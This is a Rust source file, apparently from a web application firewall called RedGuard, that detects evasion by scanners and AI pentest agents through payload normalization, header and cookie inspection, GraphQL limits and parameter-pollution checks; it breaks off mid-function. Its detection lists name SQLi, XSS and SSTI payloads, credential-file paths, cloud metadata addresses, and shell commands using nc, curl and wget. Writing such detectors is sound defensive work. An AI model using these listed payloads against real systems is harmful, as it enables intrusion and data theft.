//! Anti-WAF-Bypass & Anti-AI-Agent Evasion Defense Engine for RedGuard.
//!
//! Counters modern offensive evasion techniques used by automated scanners
//! (`sqlmap`, `nuclei`, GraphQL fuzzers) and autonomous AI pentest agents:
//!
//! 1. **Obfuscation Normalizer** ([`normalize_evasion`]): up to 3-round
//!    percent-decoding, MySQL inline/version comment stripping (`/**/`,
//!    `/*!50000...*/`), control/whitespace collapsing, Unicode fullwidth ASCII
//!    folding (`\u{FF01}`..=`\u{FF5E}` -> `!`..=`~`), and lowercasing.
//! 2. **Deep Header & Cookie Inspection** ([`inspect_headers_and_cookies`]):
//!    detects cookie-injected SQLi/XSS/LFI/CMDi/SSTI/SSRF, 403-bypass routing
//!    headers (`X-Original-URL`, `X-Rewrite-URL`, `X-Custom-IP-Authorization`),
//!    Host-header / SSRF injection (`X-Forwarded-Host`, `X-Host`, `Forwarded`),
//!    and header-embedded SQLi/XSS/CMDi/JNDI in `Referer` and `User-Agent`.
//! 3. **GraphQL Abuse & Shallow-Parser Bypass Guard** ([`inspect_graphql`]):
//!    catches batched query flooding, excessive brace nesting depth, alias
//!    amplification (ignoring arguments/strings/comments), and schema
//!    introspection probing (`__schema`, `__type`) without falsely flagging
//!    benign `__typename` fields.
//! 4. **HTTP Parameter Pollution (HPP) Detector** ([`inspect_hpp`]): catches
//!    duplicate query keys on sensitive parameters or duplicate values carrying
//!    injection metacharacters.
//! 5. **Adaptive / Blind-Fuzzing Detector & Progressive Tarpit**
//!    ([`FuzzTracker`], [`tarpit_delay_ms`]): detects boolean-blind probing and
//!    AI feedback loops via sliding-window response-size variance and 4xx/5xx
//!    error ratios, returning a capped progressive delay.
//! 6. **Cross-IP Attacker Session Fingerprint** ([`SessionFingerprint`],
//!    [`CrossIpTracker`]): links residential-IP rotation agents via a
//!    deterministic FNV-1a 64-bit fingerprint and tracks `recon -> probe ->
//!    exploit` stage progression across rotating source IPs.

use std::collections::{HashMap, HashSet, VecDeque};
use std::sync::Mutex;

use serde::{Deserialize, Serialize};

/// Maximum rounds of iterative percent-decoding performed by [`normalize_evasion`].
pub const MAX_PERCENT_DECODE_ROUNDS: usize = 3;

/// Default maximum operations allowed in a batched GraphQL JSON array.
pub const DEFAULT_GRAPHQL_MAX_BATCH: usize = 5;
/// Default maximum selection-set brace nesting depth allowed in a GraphQL query.
pub const DEFAULT_GRAPHQL_MAX_DEPTH: usize = 12;
/// Default maximum aliased fields allowed across a GraphQL request.
pub const DEFAULT_GRAPHQL_MAX_ALIASES: usize = 15;

/// Default sliding-window duration (seconds) for [`FuzzTracker`].
pub const DEFAULT_FUZZ_WINDOW_SECS: u64 = 60;
/// Default request count threshold for [`FuzzTracker`] on a single endpoint.
pub const DEFAULT_FUZZ_THRESHOLD: usize = 12;
/// Default minimum distinct response sizes required to flag blind-fuzz variance.
pub const DEFAULT_FUZZ_DISTINCT_SIZES: usize = 4;
/// Default minimum 4xx/5xx or error-delta ratio (percentage) to flag fuzzing.
pub const DEFAULT_FUZZ_ERROR_RATIO_PCT: usize = 50;

/// Default sliding-window duration (seconds) for [`CrossIpTracker`].
pub const DEFAULT_ROTATION_WINDOW_SECS: u64 = 300;
/// Default distinct source IPs per fingerprint required to flag `distributed-rotation`.
pub const DEFAULT_ROTATION_MIN_IPS: usize = 3;

/// Upper bound on tracked in-memory keys per stateful tracker to prevent memory exhaustion.
const MAX_TRACKED_KEYS: usize = 4096;

const FNV1A_OFFSET_BASIS: u64 = 0xcbf2_9ce4_8422_2325;
const FNV1A_PRIME: u64 = 0x0000_0100_0000_01b3;

// Rule IDs in RedGuard's private anti-evasion range (990100..990699).
pub const RULE_COOKIE_SQLI: u32 = 990101;
pub const RULE_COOKIE_XSS: u32 = 990102;
pub const RULE_COOKIE_LFI: u32 = 990103;
pub const RULE_COOKIE_CMDI: u32 = 990104;
pub const RULE_COOKIE_SSTI: u32 = 990105;
pub const RULE_COOKIE_SSRF: u32 = 990106;
pub const RULE_COOKIE_JNDI: u32 = 990107;
pub const RULE_HEADER_403_BYPASS: u32 = 990110;
pub const RULE_HEADER_HOST_SSRF: u32 = 990111;
pub const RULE_HEADER_SQLI: u32 = 990112;
pub const RULE_HEADER_XSS: u32 = 990113;
pub const RULE_HEADER_CMDI: u32 = 990114;
pub const RULE_HEADER_JNDI: u32 = 990115;
pub const RULE_GRAPHQL_BATCH: u32 = 990201;
pub const RULE_GRAPHQL_DEPTH: u32 = 990202;
pub const RULE_GRAPHQL_ALIASES: u32 = 990203;
pub const RULE_GRAPHQL_INTROSPECTION: u32 = 990204;
pub const RULE_HPP_SENSITIVE: u32 = 990301;
pub const RULE_HPP_METACHAR: u32 = 990302;
pub const RULE_ADAPTIVE_FUZZ: u32 = 990401;
pub const RULE_DISTRIBUTED_ROTATION: u32 = 990501;

/// Structured finding produced by any anti-evasion detector.
#[derive(Serialize, Deserialize, Debug, Clone, PartialEq, Eq)]
pub struct EvasionFinding {
    pub rule_id: u32,
    pub tag: String,
    pub category: String,
    pub score: u32,
    pub location: String,
    pub detail: String,
}

impl EvasionFinding {
    fn new(
        rule_id: u32,
        tag: impl Into<String>,
        category: impl Into<String>,
        score: u32,
        location: impl Into<String>,
        detail: impl Into<String>,
    ) -> Self {
        Self {
            rule_id,
            tag: tag.into(),
            category: category.into(),
            score,
            location: location.into(),
            detail: detail.into(),
        }
    }
}

// ============================================================================
// 1. Obfuscation Normalizer
// ============================================================================

/// Normalizes evasion-obfuscated HTTP input for canonical signature matching.
///
/// Transformations applied:
/// 1. Unicode fullwidth ASCII (`\u{FF01}`..=`\u{FF5E}` -> `!`..=`~`) and
///    ideographic space (`\u{3000}` -> `' '`) folding (before and after decoding).
/// 2. Iterative percent-decoding up to [`MAX_PERCENT_DECODE_ROUNDS`] (3) rounds,
///    stopping early once stable, decoding UTF-8 byte sequences lossily.
/// 3. SQL inline and MySQL version comment stripping:
///    - `/*!50000SELECT*/` / `/*!UNION*/` -> inner tokens preserved (` select `, ` union `).
///    - `/**/` / `/*comment*/` -> collapsed to a single space token separator.
/// 4. Collapses tabs, newlines, carriage returns, NUL bytes (`\0`), and repeated
///    ASCII whitespace into single spaces, then trims and lowercases.
pub fn normalize_evasion(input: &str) -> String {
    let mut current = fold_fullwidth_ascii(input);

    for _ in 0..MAX_PERCENT_DECODE_ROUNDS {
        let (decoded, changed) = percent_decode_once(&current);
        current = decoded;
        if !changed {
            break;
        }
    }

    let folded = fold_fullwidth_ascii(&current);
    let uncommented = strip_sql_comments(&folded);
    collapse_whitespace_and_nuls(&uncommented).to_lowercase()
}

fn fold_fullwidth_ascii(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for c in input.chars() {
        if ('\u{FF01}'..='\u{FF5E}').contains(&c)
            && let Some(mapped) = char::from_u32(c as u32 - 0xFEE0)
        {
            out.push(mapped);
        } else if c == '\u{3000}' {
            out.push(' ');
        } else {
            out.push(c);
        }
    }
    out
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn percent_decode_once(input: &str) -> (String, bool) {
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    let mut changed = false;

    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && let (Some(hi), Some(lo)) = (hex_val(bytes[i + 1]), hex_val(bytes[i + 2]))
        {
            out.push((hi << 4) | lo);
            i += 3;
            changed = true;
            continue;
        }
        out.push(bytes[i]);
        i += 1;
    }

    if !changed {
        return (input.to_string(), false);
    }

    (String::from_utf8_lossy(&out).into_owned(), true)
}

fn strip_sql_comments(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;

    while i < bytes.len() {
        if bytes[i] == b'/'
            && i + 1 < bytes.len()
            && bytes[i + 1] == b'*'
            && let Some(rel_end) = input[i + 2..].find("*/")
        {
            let inner = &input[i + 2..i + 2 + rel_end];
            if let Some(after_bang) = inner.strip_prefix('!') {
                // MySQL version/conditional comment: keep inner SQL tokens after optional version digits.
                let tokens = after_bang.trim_start_matches(|c: char| c.is_ascii_digit());
                out.push(' ');
                out.push_str(tokens);
                out.push(' ');
            } else {
                // Regular SQL inline comment acts as a whitespace token boundary.
                out.push(' ');
            }
            i = i + 2 + rel_end + 2;
            continue;
        }
        // Advance one UTF-8 char safely.
        if let Some(ch) = input[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }

    out
}

fn collapse_whitespace_and_nuls(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut prev_space = true; // trims leading whitespace

    for ch in input.chars() {
        let is_ws = ch == '\0'
            || ch == '\t'
            || ch == '\n'
            || ch == '\r'
            || ch == '\x0b'
            || ch == '\x0c'
            || ch == ' ';
        if is_ws {
            if !prev_space {
                out.push(' ');
                prev_space = true;
            }
        } else {
            out.push(ch);
            prev_space = false;
        }
    }

    if out.ends_with(' ') {
        out.pop();
    }
    out
}

// ============================================================================
// 2. Deep Header & Cookie Inspection
// ============================================================================

const SQLI_PATTERNS: &[&str] = &[
    "union select",
    "union all select",
    "' or '1'='1",
    "' or 1=1",
    "\" or \"1\"=\"1",
    "\" or 1=1",
    "or 1=1--",
    "or 1=1#",
    "' and '1'='1",
    "' and 1=1",
    "' and 1=2",
    "admin'--",
    "admin'#",
    "sleep(",
    "pg_sleep(",
    "benchmark(",
    "waitfor delay",
    "dbms_pipe.receive_message",
    "information_schema",
    "extractvalue(",
    "updatexml(",
    "load_file(",
    "into outfile",
    "into dumpfile",
    "select * from",
    "select @@",
    "having 1=1",
    "order by 1--",
];

const XSS_PATTERNS: &[&str] = &[
    "<script",
    "</script",
    "javascript:",
    "vbscript:",
    "onerror=",
    "onload=",
    "onfocus=",
    "onmouseover=",
    "onclick=",
    "<svg ",
    "<svg/",
    "<iframe",
    "<img ",
    "document.cookie",
    "document.domain",
    "window.location",
    "alert(",
    "prompt(",
    "confirm(",
    "fromcharcode",
];

const LFI_PATTERNS: &[&str] = &[
    "../",
    "..\\",
    "/etc/passwd",
    "/etc/shadow",
    "/proc/self/",
    "win.ini",
    "boot.ini",
    "c:\\windows",
    "php://filter",
    "php://input",
    "expect://",
    "file:///",
];

const CMDI_PATTERNS: &[&str] = &[
    ";id",
    "|id",
    "&&id",
    "; id",
    "| id",
    "&& id",
    ";whoami",
    "|whoami",
    "&&whoami",
    "; whoami",
    "| whoami",
    "&& whoami",
    ";uname",
    "|uname",
    ";cat ",
    "|cat ",
    "&&cat ",
    ";ls ",
    "|ls ",
    ";nc ",
    "|nc ",
    ";curl ",
    "|curl ",
    ";wget ",
    "|wget ",
    "/bin/sh",
    "/bin/bash",
    "cmd.exe",
    "powershell",
    "`id`",
    "`whoami`",
    "${ifs}",
    "$ifs",
];

const SSTI_PATTERNS: &[&str] = &[
    "{{7*7}}",
    "{{7*'7'}}",
    "${7*7}",
    "#{7*7}",
    "<%=7*7%>",
    "*{7*7}",
    "{{config",
    "{{self",
    "__class__",
    "__mro__",
    "__subclasses__",
    "__globals__",
    "__builtins__",
    "__import__",
    "lipsum.__globals__",
    "cycler.__init__",
    "freemarker.template",
    "java.lang.runtime",
    "getruntime().exec",
    "{{exec(",
    "{{read(",
];

const SSRF_PATTERNS: &[&str] = &[
    "169.254.169.254",
    "169.254.170.2",
    "metadata.google.internal",
    "metadata.goog",
    "100.100.100.200",
    "gopher://",
    "dict://",
    "ldap://",
    "ldaps://",
    "tftp://",
    "file:///",
    "http://127.0.0.1",
    "https://127.0.0.1",
    "http://localhost",
    "https://localhost",
    "http://[::1]",
    "https://[::1]",
    "http://0.0.0.0",
    "http://0x7f000001",
    "http://2130706433",
];

const JNDI_PATTERNS: &[&str] = &[
    "${jndi:",
    "jndi:ldap",
    "jndi:ldaps",
    "jndi:rmi",
    "jndi:dns",
    "jndi:iiop",
    "jndi:corba",
    "jndi:http",
    "${lower:j}",
    "${upper:j}",
];

const BYPASS_403_PATHS: &[&str] = &[
    "/admin",
    "/.env",
    "/internal",
    "/actuator",
    "/debug",
    "/metrics",
    "/console",
    "/manager",
    "/wp-admin",
    "/.git",
    "/config",
    "/secret",
    "/private",
    "/swagger",
    "/phpinfo",
    "/server-status",
    "../",
];

const HOST_SSRF_TARGETS: &[&str] = &[
    "169.254.169.254",
    "169.254.170.2",
    "metadata.google.internal",
    "metadata.goog",
    "100.100.100.200",
    "localhost",
    "127.0.0.1",
    "[::1]",
    "::1",
    "0.0.0.0",
    "0x7f000001",
    "2130706433",
];

const IP_AUTH_BYPASS_VALUES: &[&str] = &[
    "127.0.0.1",
    "localhost",
    "::1",
    "0.0.0.0",
    "10.",
    "192.168.",
    "172.16.",
    "169.254.",
    "2130706433",
    "0x7f",
];

fn match_any(haystack: &str, needles: &[&'static str]) -> Option<&'static str> {
    needles.iter().copied().find(|n| haystack.contains(n))
}

fn contains_shell_cmd_sub(norm: &str) -> bool {
    if let Some(start) = norm.find("$(")
        && let Some(end) = norm[start + 2..].find(')')
    {
        let inner = norm[start + 2..start + 2 + end].trim();
        return !inner.is_empty()
            && inner
                .chars()
                .next()
                .is_some_and(|c| c.is_ascii_alphabetic() || c == '/');
    }
    false
}

/// Inspects HTTP headers and every `Cookie` `k=v` pair for WAF-bypass payloads.
///
/// Covers:
/// - Cookie-injected SQLi, XSS, LFI, CMDi, SSTI, SSRF, and JNDI payloads
///   (normalized via [`normalize_evasion`]).
/// - 403-bypass header spoofing (`x-original-url`, `x-rewrite-url`,
///   `x-custom-ip-authorization`).
/// - Host-header / SSRF injection (`x-forwarded-host`, `x-host`, `forwarded`).
/// - Header-embedded SQLi, XSS, CMDi, and JNDI payloads in `referer`,
///   `user-agent`, and routing headers.
pub fn inspect_headers_and_cookies<K, V>(headers: &[(K, V)]) -> Vec<EvasionFinding>
where
    K: AsRef<str>,
    V: AsRef<str>,
{
    let mut findings = Vec::new();

    for (raw_name, raw_val) in headers {
        let name = raw_name.as_ref().trim().to_ascii_lowercase();
        let val = raw_val.as_ref();

        match name.as_str() {
            "cookie" => inspect_cookie_header(val, &mut findings),
            "x-original-url" | "x-rewrite-url" => {
                let norm = normalize_evasion(val);
                if let Some(pat) = match_any(&norm, BYPASS_403_PATHS) {
                    findings.push(EvasionFinding::new(
                        RULE_HEADER_403_BYPASS,
                        "header-403-bypass",
                        "bypass",
                        5,
                        format!("header:{name}"),
                        format!("403 bypass header spoofing targeting sensitive path '{pat}'"),
                    ));
                }
                inspect_header_payloads(&name, &norm, &mut findings);
            }
            "x-custom-ip-authorization" => {
                let norm = normalize_evasion(val);
                if let Some(pat) = match_any(&norm, IP_AUTH_BYPASS_VALUES) {
                    findings.push(EvasionFinding::new(
                        RULE_HEADER_403_BYPASS,
                        "header-403-bypass",
                        "bypass",
                        5,
                        format!("header:{name}"),
                        format!("403 bypass IP authorization spoof '{pat}'"),
                    ));
                }
            }
            "x-forwarded-host" | "x-host" => {
                let trimmed = val.trim();
                let norm = normalize_evasion(trimmed);
                let has_internal_ws = trimmed.chars().any(char::is_whitespace)
                    || norm.contains(' ')
                    || trimmed.contains('\r')
                    || trimmed.contains('\n');
                let has_at = norm.contains('@');
                let ssrf_target = match_any(&norm, HOST_SSRF_TARGETS);
                let has_scheme = norm.contains("://");

                if let Some(target) = ssrf_target {
                    findings.push(EvasionFinding::new(
                        RULE_HEADER_HOST_SSRF,
                        "header-host-ssrf",
                        "ssrf",
                        5,
                        format!("header:{name}"),
                        format!("host header SSRF targeting internal/metadata host '{target}'"),
                    ));
                } else if has_at || has_internal_ws || has_scheme {
                    let reason = if has_at {
                        "userinfo '@' injection"
                    } else if has_scheme {
                        "embedded URL scheme"
                    } else {
                        "embedded whitespace/header-splitting"
                    };
                    findings.push(EvasionFinding::new(
                        RULE_HEADER_HOST_SSRF,
                        "header-host-ssrf",
                        "ssrf",
                        5,
                        format!("header:{name}"),
                        format!("host header injection via {reason}"),
                    ));
                }
                inspect_header_payloads(&name, &norm, &mut findings);
            }
            "forwarded" => {
                let norm = normalize_evasion(val);
                inspect_forwarded_header(&norm, &mut findings);
                inspect_header_payloads(&name, &norm, &mut findings);
            }
            "referer" | "user-agent" => {
                let norm = normalize_evasion(val);
                inspect_header_payloads(&name, &norm, &mut findings);
            }
            _ => {}
        }
    }

    findings
}

fn inspect_cookie_header(raw_cookie: &str, findings: &mut Vec<EvasionFinding>) {
    for segment in raw_cookie.split(';') {
        let trimmed = segment.trim();
        if trimmed.is_empty() {
            continue;
        }
        let (raw_k, raw_v) = match trimmed.split_once('=') {
            Some((k, v)) => (k.trim(), v.trim()),
            None => ("<unnamed>", trimmed),
        };
        let norm_k = normalize_evasion(raw_k);
        let norm_v = normalize_evasion(raw_v);
        let location = format!("cookie:{norm_k}");

        let check_both = |patterns: &[&'static str]| -> Option<&'static str> {
            match_any(&norm_v, patterns).or_else(|| match_any(&norm_k, patterns))
        };

        if let Some(pat) = check_both(SQLI_PATTERNS) {
            findings.push(EvasionFinding::new(
                RULE_COOKIE_SQLI,
                "cookie-sqli",
                "sqli",
                5,
                location.clone(),
                format!("SQLi payload detected in cookie (matched '{pat}')"),
            ));
        }
        if let Some(pat) = check_both(XSS_PATTERNS) {
            findings.push(EvasionFinding::new(
                RULE_COOKIE_XSS,
                "cookie-xss",
                "xss",
                5,
                location.clone(),
                format!("XSS payload detected in cookie (matched '{pat}')"),
            ));
        }
        if let Some(pat) = check_both(LFI_PATTERNS) {
            findings.push(EvasionFinding::new(
                RULE_COOKIE_LFI,
                "cookie-lfi",
                "lfi",
                5,
                location.clone(),
                format!("LFI/path traversal payload detected in cookie (matched '{pat}')"),
            ));
        }
        if let Some(pat) = check_both(CMDI_PATTERNS) {
            findings.push(EvasionFinding::new(
                RULE_COOKIE_CMDI,
                "cookie-cmdi",
                "cmdi",
                5,
                location.clone(),
                format!("command injection payload detected in cookie (matched '{pat}')"),
            ));
        } else if contains_shell_cmd_sub(&norm_v) || contains_shell_cmd_sub(&norm_k) {
            findings.push(EvasionFinding::new(
                RULE_COOKIE_CMDI,
                "cookie-cmdi",
                "cmdi",
                5,
                location.clone(),
                "command substitution $(...) detected in cookie",
            ));
        }
        if let Some(pat) = check_both(SSTI_PATTERNS) {
            findings.push(EvasionFinding::new(
                RULE_COOKIE_SSTI,
                "cookie-ssti",
                "ssti",
                5,
                location.clone(),
                format!("SSTI payload detected in cookie (matched '{pat}')"),
            ));
        }
        if let Some(pat) = check_both(SSRF_PATTERNS) {
            findings.push(EvasionFinding::new(
                RULE_COOKIE_SSRF,
                "cookie-ssrf",
                "ssrf",
                5,
                location.clone(),
                format!("SSRF payload detected in cookie (matched '{pat}')"),
            ));
        }
        if let Some(pat) = check_both(JNDI_PATTERNS) {
            findings.push(EvasionFinding::new(
                RULE_COOKIE_JNDI,
                "cookie-jndi",
                "jndi",
                5,
                location,
                format!("JNDI lookup payload detected in cookie (matched '{pat}')"),
            ));
        }
    }
}

fn inspect_forwarded_header(norm: &str, findings: &mut Vec<EvasionFinding>) {
    for part in norm.split([',', ';']) {
        let trimmed = part.trim();
        let Some((k, v)) = trimmed.split_once('=') else {
            continue;
        };
        let key = k.trim();
        let val = v.trim().trim_matches('"');
        if key == "host" || key == "for" || key == "by" {
            if let Some(target) = match_any(val, HOST_SSRF_TARGETS) {
                findings.push(EvasionFinding::new(
                    RULE_HEADER_HOST_SSRF,
                    "header-host-ssrf",
                    "ssrf",
                    5,
                    "header:forwarded",
                    format!(
                        "Forwarded '{key}' directive targeting internal/metadata host '{target}'"
                    ),
                ));
                return;
            }
            if key == "host" && (val.contains('@') || val.contains(' ')) {
                findings.push(EvasionFinding::new(
                    RULE_HEADER_HOST_SSRF,
                    "header-host-ssrf",
                    "ssrf",
                    5,
                    "header:forwarded",
                    "Forwarded 'host' directive contains '@' or whitespace injection",
                ));
                return;
            }
        }
    }
}

fn inspect_header_payloads(header_name: &str, norm: &str, findings: &mut Vec<EvasionFinding>) {
    let location = format!("header:{header_name}");

    if let Some(pat) = match_any(norm, SQLI_PATTERNS) {
        findings.push(EvasionFinding::new(
            RULE_HEADER_SQLI,
            "header-sqli",
            "sqli",
            5,
            location.clone(),
            format!("SQLi payload detected in {header_name} (matched '{pat}')"),
        ));
    }
    if let Some(pat) = match_any(norm, XSS_PATTERNS) {
        findings.push(EvasionFinding::new(
            RULE_HEADER_XSS,
            "header-xss",
            "xss",
            5,
            location.clone(),
            format!("XSS payload detected in {header_name} (matched '{pat}')"),
        ));
    }
    if let Some(pat) = match_any(norm, CMDI_PATTERNS) {
        findings.push(EvasionFinding::new(
            RULE_HEADER_CMDI,
            "header-cmdi",
            "cmdi",
            5,
            location.clone(),
            format!("CMDi payload detected in {header_name} (matched '{pat}')"),
        ));
    } else if contains_shell_cmd_sub(norm) {
        findings.push(EvasionFinding::new(
            RULE_HEADER_CMDI,
            "header-cmdi",
            "cmdi",
            5,
            location.clone(),
            format!("command substitution $(...) detected in {header_name}"),
        ));
    }
    if let Some(pat) = match_any(norm, JNDI_PATTERNS) {
        findings.push(EvasionFinding::new(
            RULE_HEADER_JNDI,
            "header-jndi",
            "jndi",
            5,
            location,
            format!("JNDI payload detected in {header_name} (matched '{pat}')"),
        ));
    }
}

// ============================================================================
// 3. GraphQL Abuse & Shallow-Parser Bypass Guard
// ============================================================================

/// Threshold configuration for [`inspect_graphql`].
#[derive(Serialize, Deserialize, Debug, Clone, PartialEq, Eq)]
pub struct GraphqlLimits {
    pub max_batch: usize,
    pub max_depth: usize,
    pub max_aliases: usize,
}

impl Default for GraphqlLimits {
    fn default() -> Self {
        Self {
            max_batch: DEFAULT_GRAPHQL_MAX_BATCH,
            max_depth: DEFAULT_GRAPHQL_MAX_DEPTH,
            max_aliases: DEFAULT_GRAPHQL_MAX_ALIASES,
        }
    }
}

/// Inspects potential GraphQL requests for batch flooding, excessive nesting
/// depth, alias amplification, and schema introspection probing.
///
/// Triggers when `path` contains `/graphql` (case-insensitive) OR `body`
/// contains `"query"` or `"operationName"`.
pub fn inspect_graphql(path: &str, body: &str, limits: &GraphqlLimits) -> Vec<EvasionFinding> {
    let mut findings = Vec::new();
    let trimmed = body.trim();
    if trimmed.is_empty() {
        return findings;
    }

    let path_is_gql = path.to_ascii_lowercase().contains("/graphql");
    let body_looks_gql = trimmed.contains("\"query\"") || trimmed.contains("\"operationName\"");
    if !path_is_gql && !body_looks_gql {
        return findings;
    }

    let mut queries: Vec<String> = Vec::new();

    match serde_json::from_str::<serde_json::Value>(trimmed) {
        Ok(serde_json::Value::Array(items)) => {
            if items.len() > limits.max_batch {
                findings.push(EvasionFinding::new(
                    RULE_GRAPHQL_BATCH,
                    "graphql-batch-flood",
                    "graphql",
                    5,
                    "graphql:batch",
                    format!(
                        "batched GraphQL array contains {} operations (max {})",
                        items.len(),
                        limits.max_batch
                    ),
                ));
            }
            for item in items {
                if let Some(q) = item.get("query").and_then(serde_json::Value::as_str) {
                    queries.push(q.to_string());
                }
            }
        }
        Ok(serde_json::Value::Object(map)) => {
            if let Some(q) = map.get("query").and_then(serde_json::Value::as_str) {
                queries.push(q.to_string());
            }
        }
        Ok(_) => {}
        Err(_) => {
            // Raw `application/graphql` query or malformed body sent to a GraphQL endpoint.
            if path_is_gql {
                queries.push(trimmed.to_string());
            }
        }
    }

    let mut max_observed_depth = 0usize;
    let mut total_aliases = 0usize;
    let mut introspection_hit: Option<&'static str> = None;

    for q in &queries {
        let stats = analyze_graphql_query(q);
        if stats.max_depth > max_observed_depth {
            max_observed_depth = stats.max_depth;
        }
        total_aliases = total_aliases.saturating_add(stats.alias_count);
        if introspection_hit.is_none() {
            introspection_hit = stats.introspection_token;
        }
    }

    if max_observed_depth > limits.max_depth {
        findings.push(EvasionFinding::new(
            RULE_GRAPHQL_DEPTH,
            "graphql-depth-exceeded",
            "graphql",
            5,
            "graphql:depth",
            format!(
                "GraphQL selection nesting depth {} exceeds limit {}",
                max_observed_depth, limits.max_depth
            ),
        ));
    }

    if total_aliases > limits.max_aliases {
        findings.push(EvasionFinding::new(
            RULE_GRAPHQL_ALIASES,
            "graphql-alias-amplification",
            "graphql",
            5,
            "graphql:aliases",
            format!(
                "GraphQL query uses {} aliased fields (max {})",
                total_aliases, limits.max_aliases
            ),
        ));
    }

    if let Some(tok) = introspection_hit {
        findings.push(EvasionFinding::new(
            RULE_GRAPHQL_INTROSPECTION,
            "graphql-introspection",
            "graphql",
            4,
            "graphql:introspection",
            format!("GraphQL schema introspection probing detected ('{tok}')"),
        ));
    }

    findings
}

#[derive(Debug, Default)]
struct GraphqlQueryStats {
    max_depth: usize,
    alias_count: usize,
    introspection_token: Option<&'static str>,
}

/// Lexes a GraphQL document while skipping string literals (`"..."`, `"""..."""`)
/// and `# ...` line comments so attackers cannot spoof or hide structural depth,
/// aliases, or introspection keywords.
fn analyze_graphql_query(query: &str) -> GraphqlQueryStats {
    let bytes = query.as_bytes();
    let mut i = 0;
    let mut brace_depth = 0usize;
    let mut paren_depth = 0usize;
    let mut bracket_depth = 0usize;
    let mut prev_ident_non_var = false;
    let mut stats = GraphqlQueryStats::default();

    while i < bytes.len() {
        let b = bytes[i];

        // Skip `#` line comment
        if b == b'#' {
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            continue;
        }

        // Skip GraphQL block string `"""..."""` or regular string `"..."`
        if b == b'"' {
            prev_ident_non_var = false;
            if i + 2 < bytes.len() && bytes[i + 1] == b'"' && bytes[i + 2] == b'"' {
                i += 3;
                let mut closed = false;
                while i + 2 < bytes.len() {
                    if bytes[i] == b'\\' && i + 3 < bytes.len() {
                        i += 2;
                        continue;
                    }
                    if bytes[i] == b'"' && bytes[i + 1] == b'"' && bytes[i + 2] == b'"' {
                        i += 3;
                        closed = true;
                        break;
                    }
                    i += 1;
                }
                if !closed {
                    i = bytes.len();
                }
            } else {
                i += 1;
                while i < bytes.len() {
                    if bytes[i] == b'\\' {
                        i = (i + 2).min(bytes.len());
                        continue;
                    }
                    if bytes[i] == b'"' {
                        i += 1;
                        break;
                    }
                    i += 1;
                }
            }
            continue;
        }

        // Skip whitespace and commas (GraphQL treats commas as insignificant whitespace)
        if b.is_ascii_whitespace() || b == b',' {
            i += 1;
            continue;
        }

        match b {
            b'{' => {
                brace_depth += 1;
                if brace_depth > stats.max_depth {
                    stats.max_depth = brace_depth;
                }
                prev_ident_non_var = false;
                i += 1;
            }
            b'}' => {
                brace_depth = brace_depth.saturating_sub(1);
                prev_ident_non_var = false;
                i += 1;
            }
            b'(' => {
                paren_depth += 1;
                prev_ident_non_var = false;
                i += 1;
            }
            b')' => {
                paren_depth = paren_depth.saturating_sub(1);
                prev_ident_non_var = false;
                i += 1;
            }
            b'[' => {
                bracket_depth += 1;
                prev_ident_non_var = false;
                i += 1;
            }
            b']' => {
                bracket_depth = bracket_depth.saturating_sub(1);
                prev_ident_non_var = false;
                i += 1;
            }
            b':' => {
                // Outside arguments `( ... )` and list literals `[ ... ]`, `alias: field` is a GraphQL alias.
                if paren_depth == 0 && bracket_depth == 0 && brace_depth > 0 && prev_ident_non_var {
                    stats.alias_count += 1;
                }
                prev_ident_non_var = false;
                i += 1;
            }
            b'$' => {
                // Variable token `$name` is never an alias.
                prev_ident_non_var = false;
                i += 1;
                while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_') {
                    i += 1;
                }
            }
            _ if b.is_ascii_alphabetic() || b == b'_' => {
                let start = i;
                i += 1;
                while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_') {
                    i += 1;
                }
                let ident = &query[start..i];
                if stats.introspection_token.is_none() {
                    if ident == "__schema" {
                        stats.introspection_token = Some("__schema");
                    } else if ident == "__type" {
                        stats.introspection_token = Some("__type");
                    }
                }
                prev_ident_non_var = true;
            }
            _ => {
                prev_ident_non_var = false;
                i += 1;
            }
        }
    }

    stats
}

// ============================================================================
// 4. HTTP Parameter Pollution (HPP) Detector
// ============================================================================

const HPP_SENSITIVE_KEYS: &[&str] = &[
    "id", "user", "role", "admin", "token", "redirect", "next", "url", "file", "q", "cmd", "host",
];

const HPP_METACHARS: &[&str] = &["'", "\"", "<", ">", ";", "..", "//"];

/// Detects HTTP Parameter Pollution (HPP) in a request target or query string.
///
/// Flags duplicate query parameter keys (appearing `>= 2` times after canonical
/// normalization) when:
/// - The key is in the sensitive parameter list (`id`, `user`, `role`, `admin`,
///   `token`, `redirect`, `next`, `url`, `file`, `q`, `cmd`, `host`), OR
/// - Any duplicate value (raw or normalized via [`normalize_evasion`]) contains
///   injection metacharacters (`'`, `"`, `<`, `>`, `;`, `..`, `//`).
pub fn inspect_hpp(target_or_query: &str) -> Vec<EvasionFinding> {
    let mut findings = Vec::new();
    let Some(query) = extract_query_slice(target_or_query) else {
        return findings;
    };
    if query.is_empty() {
        return findings;
    }

    let mut order: Vec<String> = Vec::new();
    let mut grouped: HashMap<String, Vec<&str>> = HashMap::new();

    for part in query.split('&') {
        if part.is_empty() {
            continue;
        }
        let (raw_key, raw_val) = match part.split_once('=') {
            Some((k, v)) => (k, v),
            None => (part, ""),
        };
        let key = normalize_evasion(raw_key);
        if key.is_empty() {
            continue;
        }
        if !grouped.contains_key(&key) {
            order.push(key.clone());
        }
        grouped.entry(key).or_default().push(raw_val);
    }

    for key in order {
        let Some(values) = grouped.get(&key) else {
            continue;
        };
        if values.len() < 2 {
            continue;
        }

        let is_sensitive = HPP_SENSITIVE_KEYS.contains(&key.as_str());
        if is_sensitive {
            findings.push(EvasionFinding::new(
                RULE_HPP_SENSITIVE,
                "hpp-sensitive-duplicate",
                "hpp",
                4,
